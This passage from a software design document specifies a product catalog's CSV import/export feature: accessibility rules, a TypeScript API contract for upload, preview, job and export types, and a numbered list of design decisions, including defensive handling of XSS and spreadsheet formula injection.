- The preview table follows the shared `<Table>` contract: required `caption`, `<TableCell asHeader>`
  for the row-number cell, `numeric` on counts. Row status is `<StatusBadge>` (icon + word +
  colour), never colour alone.
- The dropzone is a real `<input type="file">` with a visible `<label>`; the drop target is
  decorative and `aria-hidden`. Keyboard-only completion of the whole wizard is an explicit test.
- Errors: `<ErrorSummary>` above the mapping and validate steps with anchor links to the offending
  control, focus moved to it after a failed submit. `<FormAlert>` for non-field errors.
- Role-gated: `useCan("admin","manager")` **hides** every import control for viewers; the export
  button is visible to all three roles.
- axe assertion on every step and on every dialog, per frontend contract §10.3.

### 13.6 `types/imports.ts` — the shared contract

```ts
import type { Paginated } from "@/types/api";

export const MAX_CSV_BYTES = 25 * 1024 * 1024;   // 26214400
export const MAX_CSV_ROWS  = 50_000;

export const IMPORT_TARGET_FIELDS = [
  "name", "sku", "description", "price", "compare_at_price",
  "cost", "status", "tags", "category_path",
] as const;
export type ImportTargetField = (typeof IMPORT_TARGET_FIELDS)[number];

/** null = the column is ignored. Keys are CSV header strings. */
export type ColumnMapping = Record<string, ImportTargetField | null>;

export interface ImportOptions {
  update_existing_by_sku: boolean;
  create_missing_categories: boolean;
}

export type JobStatus =
  | "queued" | "processing" | "completed" | "completed_with_errors" | "failed";

export interface RowError {
  column: string | null;
  field: ImportTargetField | null;
  issue: string;
  message: string;
}

export interface ImportRowError extends RowError {
  /** 1-based SOURCE LINE. Header is 1, so the first data row is 2. */
  row_number: number;
  value: string | null;
  sku: string | null;
}

// --- POST /v1/imports/uploads ----------------------------------------------
export interface CsvPresignRequest  { filename: string; content_type: string; size_bytes: number }
export interface CsvPresignResponse {
  upload_url: string;
  /** Opaque and signed. Append ALL of these BEFORE the file part. */
  fields: Record<string, string>;
  storage_key: string;
  expires_at: string;
  max_bytes: number;
  max_rows: number;
}

// --- POST /v1/imports/preview ----------------------------------------------
export interface ImportPreviewRequest {
  file_key: string;
  column_mapping: ColumnMapping;
  options: ImportOptions;
}
export interface PreviewRow {
  row_number: number;
  status: "ok" | "warning" | "error";
  values: Partial<Record<ImportTargetField, string>>;
  errors: RowError[];
}
export interface ImportPreviewResponse {
  headers: string[];
  suggested_mapping: ColumnMapping;
  delimiter: string;
  total_rows: number;
  new_row_count: number;
  existing_row_count: number;
  sample: PreviewRow[];          // first 100 data rows
  sample_error_rows: number;
  plan: {
    resource: "products";
    used: number;
    limit: number | null;        // null = unlimited
    plan: "free" | "starter" | "pro";
    after_import: number;
    would_exceed: boolean;
  };
}

// --- POST /v1/imports, GET /v1/imports[/{id}] ------------------------------
export interface CreateImportRequest extends ImportPreviewRequest {}

export interface ImportJob {
  id: string;
  status: JobStatus;
  source_filename: string | null;
  options: ImportOptions;
  total_rows: number | null;
  processed_rows: number;
  success_rows: number;
  created_rows: number;
  updated_rows: number;
  error_rows: number;
  error_count: number;
  progress: number;                    // 0..1; exactly 1 only in a terminal state
  error_report_url: string | null;
  error_preview: ImportRowError[];     // first 10, never null
  error_code: string | null;
  error_message: string | null;
  created_by: { id: string; full_name: string } | null;
  created_at: string;
  started_at: string | null;
  finished_at: string | null;
}
export type ImportJobList = Paginated<ImportJob>;

export interface ErrorReportLink {
  download_url: string;
  expires_at: string;                  // ~15 minutes out
  filename: string;
  error_rows: number;
  error_count: number;
}

// --- Exports ----------------------------------------------------------------
/** Exactly the GET /v1/products filter vocabulary. page/limit are REJECTED. */
export interface ExportFilters {
  q?: string;
  category_id?: string;
  status?: "draft" | "active" | "archived";
  price_min?: string;
  price_max?: string;
  tags?: string;                       // comma-separated
  sort?: string;
}
export interface CreateExportRequest { filters: ExportFilters }

export interface ExportJob {
  id: string;
  status: JobStatus;
  filters: ExportFilters;
  row_count: number | null;
  file_bytes: number | null;
  download_url: string | null;         // non-null only when status === "completed"
  expires_at: string | null;           // ~1 hour from THIS response
  filename: string | null;
  error_code: string | null;
  error_message: string | null;
  created_at: string;
  finished_at: string | null;
}
export type ExportJobList = Paginated<ExportJob>;

// --- Errors -----------------------------------------------------------------
export type ImportExportErrorCode =
  | "VALIDATION_ERROR"        // 400
  | "FILE_TOO_LARGE"          // 400
  | "UNSUPPORTED_MEDIA_TYPE"  // 400
  | "UPLOAD_NOT_FOUND"        // 400
  | "TOO_MANY_ROWS"           // 400
  | "UNAUTHENTICATED"         // 401
  | "PLAN_LIMIT_REACHED"      // 402
  | "FORBIDDEN"               // 403
  | "NOT_FOUND"               // 404
  | "CONFLICT"                // 409  (retry of a non-retryable job)
  | "INVALID_MAPPING"         // 422
  | "JOB_LIMIT_REACHED"       // 429  (+ Retry-After)
  | "RATE_LIMITED"            // 429
  | "INTERNAL";               // 500

/** 422 INVALID_MAPPING — details is an OBJECT. */
export interface InvalidMappingDetails {
  missing: ImportTargetField[];
  unknown_headers: string[];
  duplicate_targets: ImportTargetField[];
}
/** 429 JOB_LIMIT_REACHED — details is an OBJECT. */
export interface JobLimitDetails { active: number; limit: number }
/** 400 TOO_MANY_ROWS / FILE_TOO_LARGE — details is an OBJECT. */
export interface SizeLimitDetails {
  rows?: number; max_rows?: number;
  size_bytes?: number; max_bytes?: number;
}
```

---

## 14. Divergences and decisions flagged for the orchestrator

All additive; none changes a documented column of docs/02 §3.7.

1. **Two endpoints beyond docs/03 §6:** `POST /imports/uploads` (the presign the pipeline in
   docs/01 §4.3 step 1 requires but the API spec omits) and `POST /imports/preview` (the dry-run
   docs/04 §6 step 3 requires). `POST /imports/{id}/retry` and `GET /exports` likewise implement
   flows the user-flow document specifies in prose.
2. **A separate CSV presign path rather than generalising media's.** §3.1 has the full argument:
   six of seven policy knobs differ and the `pending/`→promote step does not apply. Only the
   generic S3 mechanics move to `internal/objstore`; `media/storage.go` is untouched.
3. **`internal/objstore` is a third home for shared code**, alongside `web/` and `db/`. Justified
   by two consumers at birth and by the existing precedent of `internal/config` and
   `internal/testutil`.
4. **`product/seam.go` — an explicit feature→feature dependency.** Duplicating
   `SanitizeDescription` would let the import path keep an XSS hole the API path had closed;
   duplicating `ParseListFilters` would silently change what EXP-T01 exports. The seam is narrow,
   named, one-directional and dependency-tested. `exporter → importer` for the concurrency guard
   is the same pattern.
5. **A third table, `import_job_errors`**, beyond docs/02 §3.7's two. Required by IMP-T08 (errors
   found before a crash must survive it), and it is what lets the error report be materialised as
   a stream and `GET /imports/{id}` return an inline preview without touching S3.
6. **Extra columns on `import_jobs`:** `options`, `new_row_count`, `created_rows`, `updated_rows`,
   `error_count`, `resume_after_row`, `retry_of`, `heartbeat_at`, `error_code`, `error_message`,
   `source_filename`, `source_bytes`, `updated_at`. Each backs a stated requirement — the options
   are in the API spec's request body but had no column; `resume_after_row` and `heartbeat_at` are
   IMP-T08; the rest are the UI's summary numbers.
7. **One `imported` activity entry per job, not per product** (§7.3). 50 000 rows per import into
   a table read by a 20-item dashboard feed is the wrong trade.
8. **`POST /exports` carries no `ReadOnlyGuard`.** A past-due org must still be able to get its
   own data out. Every import mutation does carry it.
9. **`VALIDATION_ERROR` is 400 and `details` is an array**, consistent with the foundation,
   categories, products and media. The two 422s (`INVALID_MAPPING`) and 429
   (`JOB_LIMIT_REACHED`) carry object `details`, following the same
   semantic-rejection-of-a-well-formed-request rule products uses for `INVALID_CATEGORY`.
10. **The formula-injection escape is paired with a strip on import** (§10.3). Prefixing `'` on
    export alone — the common implementation — would corrupt data on every round trip and break
    EXP-T02. The inverse pair satisfies both requirements at once.
11. **Progress is not cached in Redis** (§9). The rejected alternative is recorded so it is not
    re-added.
12. **Export is not a point-in-time snapshot** (§11.2). Accepted; the alternative holds a database
    transaction open across an S3 upload.
13. **`category_path` resolves by name org-wide, not per parent** (§7.5), forced by
    `UNIQUE (organization_id, name)` on `categories`. Two new row-level issues,
    `category_path_mismatch` and `category_name_conflict`, exist only because of this constraint.
    Worth raising: it means an org cannot have both `Apparel > Men` and `Shoes > Men`, which is a
    real catalog shape and may deserve a categories-side change later. Not blocking; the importer
    reports it clearly rather than failing opaquely.
14. **`0005_import_export_jobs.sql` must run after `0003_products.sql`** (the composite FK pattern
    and the seam both assume it). It does not depend on 0004.
